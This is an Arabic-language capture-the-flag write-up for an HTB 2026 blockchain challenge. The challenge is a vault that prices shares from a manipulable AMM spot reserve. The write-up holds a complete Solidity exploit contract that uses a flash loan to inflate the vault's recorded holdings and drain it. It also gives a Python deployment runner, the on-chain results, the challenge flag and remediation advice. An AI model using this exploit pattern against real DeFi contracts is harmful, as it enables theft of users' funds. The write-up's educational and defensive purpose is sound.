---
title: "Caldrin's Day Away — HTB Cyber Apocalypse 2026 (The Salt Crown)"
author: "Shakir Mahmood"
category: "Blockchain"
difficulty: "Easy"
event: "HTB Cyber Apocalypse 2026 — The Salt Crown"
flag: "HTB{inquir3y_0ne_c4ldr1n_s0lv3d_6cb7256d35f3940980472ee7f2409384}"
tags: [blockchain, defi, solidity, flash-loan, oracle-manipulation]
lang: ar
dir: rtl
---
# Caldrin's Day Away — تحدّي HTB Cyber Apocalypse 2026 (‏"The Salt Crown"‏)

> **التصنيف:** Blockchain (Smart Contracts / DeFi) · **المستوى:** سهل · **النقاط:** 1000
> **الكاتب:** شاكر محمود

> الـflag مُدرَج أدناه لسجلّك الخاص فقط. احذف كتلة الـflag قبل أي نشر عام ما دامت المسابقة جارية.

---

## السيناريو

> *يتبع Caldrin الضجيج إلى «Sharehouse» صغير على الرصيف، حيث يترك البحّارة العملة والملح والبضائع قبل رحلاتهم الطويلة، فيحصلون في المقابل على **claim-marks** يستبدلونها عند عودتهم. مؤخّرًا وصل زوّار بحُزَمٍ متواضعة وعادوا سريعًا ليقبضوا أضعاف ما تُوقِّع. يسمّيه الحُرّاس «حظًّا من البحر»، لكنّ Caldrin يلاحظ **الشمع الباهت ذاته على كل مطالبة مشبوهة**…*

بلغة الكود: الـSharehouse هو **vault** (تودِع أصولًا، تأخذ shares، تسترِدّها لاحقًا). أحدهم يُودِع قليلًا ويسحب كثيرًا. و«الشمع الباهت» المطبوع على كل مطالبة احتيالية هو الدليل — وفي الكود، ذلك الشمع هو **price oracle يثق به الـvault ثقةً عمياء**.

## الخلاصة السريعة (TL;DR)

الـ`DocksideSharehouse` عبارة عن vault بأسلوب ERC-4626 يُشتقّ سعر الـshare فيه من `recordedHoldings`. وتضبط الدالة `recountHoldings()` قيمة `recordedHoldings` لتساوي **تقييمًا لحظيًّا (spot) يُقرأ من AMM بلا رسوم** (`DocksideMarket.crownReserve`) — أي **spot oracle قابل للتلاعب**. باستخدام الـ**flash loan** على السلسلة (`GoldhandCredit`، بمقدار 90M CROWN) نرفع `crownReserve` نحو 91 ضعفًا، ونستدعي `recountHoldings()` لتضخيم دفاتر الـvault، ثم نفكّ الـswap لنسدّد القرض، وأخيرًا **نسترِدّ shares سُكّت بثمنٍ رخيص مقابل التقييم المُضخَّم** فنحصل على payout حقيقيّ ضخم يستنزف الـvault دون عتبة الحلّ.

**الهدف (`Setup.isSolved`):** أن يصير `crownCoin.balanceOf(sharehouse) < 150_000e6` (يبدأ من `1_000_000e6`‏).

---

## 1. العقود (Contracts)

سبعة ملفات Solidity. أهم الآليات:

**`TradeToken`** — ERC-20 مُبسّط. تُنشَر منه نسختان: `CROWN` و`SALT`، وكلاهما بـ**6 decimals**.

**`DocksideMarket`** — AMM بصيغة constant-product (‏`x*y=k`‏) بلا رسوم بين CROWN وSALT، مُهيّأ بـ 1,000,000e6 / 1,000,000e6 (نسبة 1:1). ويكشف دالة تقييم يستعملها الـvault بوصفها oracle:

```solidity
function valueCargoAsOneGood(uint256 cargoMarkAmount, int128 good) external view returns (uint256) {
    uint256 reserve = good == 0 ? crownReserve : saltReserve;
    return (cargoMarkAmount * reserve) / totalCargoMarks;   // ← احتياطي لحظي، بلا TWAP وبلا حماية
}
function _amountOut(uint256 amountIn, uint256 rIn, uint256 rOut) internal pure returns (uint256) {
    return (amountIn * rOut) / (rIn + amountIn);            // ← بلا رسوم ⇒ الـround-trip شبه مجّاني
}
```

**`GoldhandCredit`** — **flash loan** أحاديّ الاستدعاء على 90,000,000e6 CROWN، ويشترط ردّ المبلغ قبل انتهاء `onQuayLoan` وإلا فشل بـ`DEBT_NOT_RETURNED`.

**`PublicStampDesk`** — يُنفِّذ `staticcall` **مُعتمَدًا مسبقًا** ويُعيد ناتجه. الأمر الوحيد المُعتمَد (المبنيّ في `Setup`) يستدعي `valueCargoAsOneGood(SHAREHOUSE_CARGO_POSITION, 0)`، أي يُعيد **crownReserve** الخاص بالـmarket.

**`DocksideSharehouse`** — الـvault. متغيّرا محاسبة، `recordedHoldings` (الأصول) و`totalClaimMarks` (الـshares)، وثلاث دوال مهمّة:

```solidity
function leaveGoods(uint256 amt) external returns (uint256 claim) {
    require(goldhandCredit.activeBorrower() == address(0), "LOAN_ACTIVE");
    require(travelPurseCredit[msg.sender] >= amt, "NO_TRAVEL_PURSE");   // سقف الإيداع
    claim = (amt * totalClaimMarks) / recordedHoldings;                 // سكّ الـshares
    crownCoin.transferFrom(msg.sender, address(this), amt);
    totalClaimMarks += claim;  recordedHoldings += amt;
}
function recountHoldings(bytes calldata order) external {
    recordedHoldings = abi.decode(stampDesk.readStampedOrder(order), (uint256));  // الدفاتر = قيمة الـoracle
}
function redeemClaim(uint256 claim) external {
    uint256 amt = (claim * recordedHoldings) / totalClaimMarks;        // الـpayout
    totalClaimMarks -= claim;
    crownCoin.transfer(msg.sender, amt);                               // ← CROWN حقيقيّ يغادر الـvault
}
```

الحالة الابتدائية: `recordedHoldings = 1_000_000e6`، و`totalClaimMarks = 990_000e18` (بحوزة sailor مزروع `0xBEEF`)، ورصيد CROWN الحقيقيّ `1_000_000e6`. وتمنحنا `Setup.takeTravelPurse()` (مرّة واحدة) **10,000e6 CROWN** مع **`travelPurseCredit`** مماثل هو الشيء الوحيد الذي يسمح لنا بالإيداع، وبذلك يُقيِّد إيداعنا بسقف 10,000e6.

## 2. الثغرة (Vulnerability)

تجتمع ثلاثة عناصر في **oracle-manipulation vault drain** كلاسيكيّ:

1. **سعر الـshare يثق بـspot oracle.** تدفع `redeemClaim` مقدار `shares × recordedHoldings / totalClaimMarks` بـCROWN *حقيقيّ*، ويمكن لأيّ أحد ضبط `recordedHoldings` على `crownReserve` **اللحظيّ** للـAMM عبر `recountHoldings`؛ بلا time-weighting وبلا حدٍّ منطقيّ.
2. **الـAMM بلا رسوم**، فرحلة CROWN→SALT→CROWN تُعيد ما وضعتَه تقريبًا (لا يُفقَد سوى dust من قسمة الأعداد الصحيحة). فالتلاعب بالسعر **شبه مجّاني**.
3. **الـflash loan يوفّر رأس المال.** بـ 90M CROWN نرفع `crownReserve` من 1M إلى ~91M طوال استدعاء واحد.

يهمّ اتجاه التلاعب: نستطيع فقط **رفع** `crownReserve` (شراء SALT بـCROWN المُقترَض)؛ أما خفضه فيتطلّب SALT لا نملكه. لا بأس — فالتضخيم هو ما نريده تحديدًا. أودِع **قبل** التضخيم (لسكّ الـshares بالسعر الأمين)، ثم ضخِّم `recordedHoldings`، ثم استرِدّ.

### الحساب

ليكن `D` = الإيداع، `T₀ = 990,000e18`، `R₀ = 1,000,000e6`، والاقتراض `B = 90,000,000e6`.

- الـshares المسكوكة: `s = D · T₀ / R₀`.
- بعد التضخيم: `recordedHoldings = crownReserve = R₀ + B = 91,000,000e6`.
- الـpayout ≈ `s · 91,000,000e6 / (T₀ + s) ≈ D · 91` (عند `s` صغيرة).

يصير رصيد الـvault بعد إيداعنا `1,000,000e6 + D`. ولدفعه دون `150,000e6` نحتاج payout `> 850,000e6 + D`، أي `D·91 > 850,000e6 + D → D > ~9,445e6`. ومحفظتنا `10,000e6`، فتنجح **`D = 9,900e6`** (مع إبقاء `100e6` كـdust buffer لتسديد القرض). الرصيد المتوقَّع النهائيّ: **≈ 117,831e6 < 150,000e6.** ✅

## 3. عقد الاستغلال

بما أن الـflash loan يستدعي `onQuayLoan` ارتدادًا، يجب أن يكون المهاجم **contract**. يقرأ كل العناوين من `Setup` فهو مستقلٌّ عن النسخة:

```solidity
function pwn(address s) external {
    ISetup setup = ISetup(s);
    _crown=IERC20(setup.crownCoin()); _salt=IERC20(setup.saltGoods());
    _house=ISharehouse(setup.sharehouse()); _gold=IGoldhand(setup.goldhandCredit());
    _market=IMarket(setup.quayMarket()); _order=setup.buildPublicRecountOrder();
    setup.takeTravelPurse();                    // ‏+10,000e6 CROWN + purse credit
    uint256 dep = 9_900e6;                       // ‏100e6 dust buffer
    _crown.approve(address(_house), dep);
    uint256 shares = _house.leaveGoods(dep);      // سكّ shares بالسعر الأمين
    _gold.borrowForOneCall(90_000_000e6, "");     // تضخيم recordedHoldings (الـcallback)
    _house.redeemClaim(shares);                   // استنزاف CROWN حقيقيّ
}
function onQuayLoan(uint256 amount, bytes calldata) external {
    _crown.approve(address(_market), amount);
    uint256 saltOut = _market.trade(int128(0), int128(1), amount, 0);  // CROWN->SALT: رفع الاحتياطي
    _house.recountHoldings(_order);                                    // recordedHoldings = crownReserve
    _salt.approve(address(_market), saltOut);
    _market.trade(int128(1), int128(0), saltOut, 0);                   // SALT->CROWN رجوعًا
    _crown.transfer(address(_gold), amount);                          // تسديد القرض
}
```

## 4. التنفيذ

جرى النشر والقيادة عبر **web3.py** + **py-solc-x** (لا حاجة إلى Foundry؛ إذ يُنزِّل `solcx` نسخة solc ويُصرِّف من Python). الـrunner المكتفي ذاتيًّا:

```python
import solcx
from web3 import Web3
RPC="http://<HOST>:<PORT>/api/<UUID>"; PK="0x<PRIVKEY>"; SETUP="0x<SETUP>"
SRC=open("Exploit.sol").read()                      # العقد من القسم 3
try: solcx.set_solc_version("0.8.20")
except Exception: solcx.install_solc("0.8.20"); solcx.set_solc_version("0.8.20")
comp=solcx.compile_source(SRC, output_values=["abi","bin"], solc_version="0.8.20")
key=[k for k in comp if k.endswith(":Exploit")][0]; ABI,BIN=comp[key]["abi"],comp[key]["bin"]
w3=Web3(Web3.HTTPProvider(RPC)); acct=w3.eth.account.from_key(PK)
me,cid=acct.address,w3.eth.chain_id; gp=max(w3.eth.gas_price,10**9)
def send(tx):                                        # ابنِ legacy tx (gasPrice وقت البناء)،
    tx["nonce"]=w3.eth.get_transaction_count(me)     # وإلا فرض web3 v7 نمط EIP-1559 ورمى
    s=acct.sign_transaction(tx)                      # خطأً عند إضافة gasPrice لاحقًا.
    return w3.eth.wait_for_transaction_receipt(w3.eth.send_raw_transaction(s.raw_transaction),120)
E=w3.eth.contract(abi=ABI,bytecode=BIN)
r=send(E.constructor().build_transaction({"from":me,"gas":2_000_000,"gasPrice":gp,"chainId":cid}))
Ei=w3.eth.contract(address=r.contractAddress,abi=ABI)
send(Ei.functions.pwn(Web3.to_checksum_address(SETUP)).build_transaction(
        {"from":me,"gas":6_000_000,"gasPrice":gp,"chainId":cid}))
```

طابقت النتيجة على السلسلة التوقّعَ إلى آخر وحدة:

```
BEFORE: sharehouse crown = 1000000000000   isSolved False
pwn status 1  gasUsed 514019
AFTER:  sharehouse crown =  117831478365   isSolved True
```

بما أن `117,831,478,365 < 150,000,000,000` ⇒ **تمّ الحلّ**. ويُعيد الـhandler الـflag (الخيار 3) أو الـ`/api/flag`.

## الـFlag

`HTB{inquir3y_0ne_c4ldr1n_s0lv3d_6cb7256d35f3940980472ee7f2409384}`

---

## السبب الجذري والمعالجة

**السبب الجذري:** استعمل الـvault **سعرًا لحظيًّا قابلًا للتلاعب** مصدرًا للحقيقة في تقييم الأصول، وجعل **AMM بلا رسوم + flash loan** تحريكَ ذلك السعر مجّانيًّا عمليًّا. سطر `recountHoldings()` الذي ينسخ `crownReserve` إلى `recordedHoldings` هو السطر القاتل الوحيد — إذ يتيح للمهاجم إعادة كتابة دفاتر الـvault إلى أيّ قيمة يستطيع فرضها لحظيًّا على الـAMM.

**المعالجات:**

1. **لا تُسعِّر الـshares من احتياطي spot أبدًا.** استعمل oracle مقاومًا للتلاعب: **TWAP**، أو feed بأسلوب Chainlink، أو محاسبة داخلية لا تتغيّر إلا عند إيداع/سحب فعليّ — لا قيمة يستطيع المهاجم ضبطها ضمن معاملة واحدة.
2. **اجعل الإيداع/الاسترداد محصّنًا ضد تحرّكات السعر في نفس الـblock.** يجب أن تحسب vaults الـERC-4626 سعرَ الـshare من *الأرصدة المملوكة والإمداد الكلّي*، لا من عرض سعرٍ خارجيّ يشوّهه flash loan.
3. **قيِّد إعادة التقييم وأخِّرها.** إن تعذّر تجنّب التقييم الخارجيّ، فحُدَّ من دلتا كل تحديث واشترِط بقاءها عبر أكثر من block (لإبطال التلاعب أحاديّ المعاملة).
4. **افترض وجود flash loans.** أيّ ثابتٍ (invariant) يصمد «لأن تحريك السعر يكلّف رأس مال» فهو مكسور — فالـflash loans تزيل قيد رأس المال كلّيًّا.

**سطر المدافع:** *إن كان مفهوم القيمة في بروتوكولك قابلًا لإعادة الكتابة داخل معاملة واحدة، فسيُعيد flash loan كتابته — مجّانًا.*

---

*كتبه شاكر محمود لأغراض تعليمية ودفاعية. HTB Cyber Apocalypse 2026 — «The Salt Crown».*

---

> **بقلم شاكر محمود** — HTB وإنستغرام: [@sudoshaker](https://app.hackthebox.com/users/sudoshaker) · GitHub: [drengir1](https://github.com/drengir1) · LinkedIn: [Shakir Mahmoud](https://www.linkedin.com/in/shaker-mahmoud-0726ba305/)
